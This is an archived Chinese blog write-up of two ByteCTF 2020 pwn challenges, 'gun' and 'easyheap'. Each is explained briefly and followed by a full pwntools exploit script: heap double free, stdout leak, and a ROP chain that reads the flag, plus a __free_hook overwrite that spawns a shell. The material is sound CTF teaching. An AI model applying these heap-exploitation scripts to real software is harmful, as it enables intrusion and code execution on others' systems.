---
title: 2020bytectf-WP
author: nuoye
blog_name: nuoye's blog
blog_url: https://nuoye-blog.github.io/
source_url: https://nuoye-blog.github.io/2020/10/25/6ff766d
published_at: '2020-10-25'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- ctf
- WP
- PWN
summary: PWNgun实现了单向的操作，buy是获取堆块，load是将堆块填入，shoot是输出堆块的信息，并进行free。 首先是leak的，直接unsortbin即可leak出libc地址。 接着由于shoot的时候没有对对链表清空，所以可以先申请9个fastbin范围的堆块，倒序load再shoot，接着再申请回7个，再将...
license: 版权归原作者所有
content_hash: sha256:27b988a8c01e4f84d430ff8e9e0de4ad690c1aeb92cef112af5385cf704b4d16
---

> **原文标题**：2020bytectf-WP
> **作者 / 博客**：nuoye（[nuoye's blog](https://nuoye-blog.github.io/)）
> **原文链接**：<https://nuoye-blog.github.io/2020/10/25/6ff766d>
> **发布日期**：2020-10-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## PWN

### gun

实现了单向的操作，buy是获取堆块，load是将堆块填入，shoot是输出堆块的信息，并进行free。

首先是leak的，直接unsortbin即可leak出libc地址。

接着由于shoot的时候没有对对链表清空，所以可以先申请9个fastbin范围的堆块，倒序load再shoot，接着再申请回7个，再将第一个载入，再进行shoot，就会将原本已经在fastbin的堆块再次free，得到double free。接着再将tcache中的7个堆块申请回来，再申请一个即可发现tcache中又存在了3个tcache，并且构成了循环，这样即可达到任意地址申请的目的。

接着第一步先申请到stdout中，进行修改write的指针到`environ`附近，从而leak出栈地址。

接着第二步将地址申请到栈上，劫持返回地址，修改rsp到堆上步骤好的rop串进行orw。

```python
from pwn import *
p = process("./gun",env = {"LD_PRELOAD":"./libc-2.31.so"})
p = remote("123.57.209.176","30772")
libc = ELF("./libc-2.31.so")
#context.log_level = 'debug'
def shoot(times):
	p.recvuntil("Action> ")
	p.sendline("1")
	p.recvuntil("Shoot time: ")
	p.sendline(str(times))
def load(idx):
	p.recvuntil("Action> ")
	p.sendline("2")
	p.recvuntil("Which one do you want to load?")
	p.sendline(str(idx))
def buy(size,data):
	p.recvuntil("Action> ")
	p.sendline("3")
	p.recvuntil("Bullet price:")
	p.sendline(str(size))
	p.recvuntil("Bullet Name: ")
	p.send(data)

p.recvuntil("Your name: ")
p.sendline("aaa")
for i in range(9):
	buy(0x88,'1111\n')
for i in range(9):
	load(8-i)
shoot(9)
buy(0x38,'\n')
load(0)
shoot(1)
p.recvuntil("Pwn! The ")
libc.address = u64(p.recv(6)+b'\x00\x00')-0x1EBBE0
print(hex(libc.address))

#io leak stack
for i in range(10):
	buy(0x38,'\n')
load(0)
shoot(10)
for i in range(7):
	buy(0x38,'\n')
load(0)
shoot(9)
p.recvuntil("Pwn! The ")
p.recvuntil("Pwn! The ")
heap = u64(p.recv(6)+b'\x00\x00')-0x770 -0x50
print(hex(heap))
for i in range(7):
	buy(0x38,'\n')
buy(0x38,p64(libc.sym['_IO_2_1_stdout_'])+b'\n')
print(hex(libc.sym['_IO_2_1_stdout_']))
buy(0x38,'\n')
buy(0x38,'\n')
buy(0x38,p64(0xfbad1800)+p64(0)*3+p64(libc.sym['environ'])+p64(libc.sym['environ']+8)+p64(libc.sym['environ']+8)+b'\n')#write1
stack = u64(p.recv(6)+b'\x00\x00')
print(hex(stack))

pop_rsp = 0x0000000000032b5a + libc.address
pop_rdi = 0x0000000000026b72 + libc.address
pop_rsi = 0x0000000000027529 + libc.address
pop_rdx_r12 = 0x000000000011c371 + libc.address
pop_rax = 0x000000000004a550 + libc.address
syscall = 0x0000000000122F29 + libc.address
ROP1 = p64(pop_rsp)
ROP1 += p64(heap+0xa60+8)

payload = b'flag\x00'.ljust(8,b'\x00')
payload += p64(pop_rax)
payload += p64(2)
payload += p64(pop_rdi)
payload += p64(heap+0xa60)
payload += p64(pop_rsi)
payload += p64(0)
payload += p64(pop_rdx_r12)
payload += p64(0)
payload += p64(0)
payload += p64(syscall)

payload += p64(pop_rax)
payload += p64(0)
payload += p64(pop_rdi)
payload += p64(3)
payload += p64(pop_rsi)
payload += p64(heap+0xa60+0x100)
payload += p64(pop_rdx_r12)
payload += p64(0x100)
payload += p64(0)
payload += p64(syscall)

payload += p64(pop_rax)
payload += p64(1)
payload += p64(pop_rdi)
payload += p64(1)
payload += p64(pop_rsi)
payload += p64(heap+0xa60+0x100)
payload += p64(pop_rdx_r12)
payload += p64(0x100)
payload += p64(0)
payload += p64(syscall)
load(0)
shoot(9)
for i in range(9):
	buy(0x18,'\n')
load(0)
shoot(9)
for i in range(7):
	buy(0x18,'\n')
load(0)
shoot(8)
for i in range(7):
	buy(0x18,'\n')
buy(0x18,p64(stack-0x100)+b'\n')
buy(0x18,'\n')
buy(0x18,'\n')
buy(0x18,ROP1+b'\n')
load(2)
shoot(1)
buy(0x200,payload+b'\n')

#gdb.attach(p,'b *$rebase(0x1B69)')
p.sendline("4")
p.recvuntil("Goodbye!")
p.interactive()
```

### easyheap

程序存在逻辑漏洞：

![image-20201025212841046](./images/01.webp)

第一次输入不符合要求的size后也会作为后面写入null字节的偏移量，通过这一漏洞可以修改一个free状态的fd，再在fd对应地址处输入值即可劫持fd，从而申请到任意地址。

首先通过0x80堆块进行leak，得到libc地址。接着用上述漏洞申请到`__free_hook`，再将其修改为system，即可getshell。

```python
from pwn import *
p = process("./easyheap",env = {"LD_PRELOAD":"./libc-2.31.so"})
p = remote("123.57.209.176","30774")
libc = ELF("./libc-2.31.so")
#context.log_level = 'debug'
def add(size,data):
	p.recvuntil(">> ")
	p.sendline("1")
	p.recvuntil("Size: ")
	p.sendline(str(size))
	p.recvuntil("Content: ")
	p.send(data)
def add2(size,data):
	p.recvuntil(">> ")
	p.sendline("1")
	p.recvuntil("Size: ")
	p.sendline(str(-4))
	p.recvuntil("Size: ")
	p.sendline(str(size))
	p.recvuntil("Content: ")
	p.send(data)
def add3(size,data):
	p.recvuntil(">> ")
	p.sendline("1")
	p.recvuntil("Size: ")
	p.sendline(str(0x91))
	p.recvuntil("Size: ")
	p.sendline(str(size))
	p.recvuntil("Content: ")
	p.send(data)
def show(idx):
	p.recvuntil(">> ")
	p.sendline("2")
	p.recvuntil("Index: ")
	p.sendline(str(idx))
def free(idx):
	p.recvuntil(">> ")
	p.sendline("3")
	p.recvuntil("Index: ")
	p.sendline(str(idx))

for i in range(8):
	add(0x80,'\n')
for i in range(8):
	free(7-i)
add2(1,'1')
show(0)
p.recvuntil("Content: ")
libc.address = u64(p.recv(6)+b'\x00\x00')-0x1EBC31
print(hex(libc.address))
for i in range(5):
	add(0x80,'\n')
for i in range(2):
	add(0x80,p64(libc.sym['__free_hook'])+b'\n')
free(3)
free(7)
free(5)
free(4)
add3(0x80,'1\n')
add(0x80,'\n')
add(0x80,'/bin/sh\x00\n')
add(0x80,p64(libc.sym['system'])+b'\n')
free(5)
#gdb.attach(p,'b *$rebase(0x1537)\nb system')

p.interactive()
```
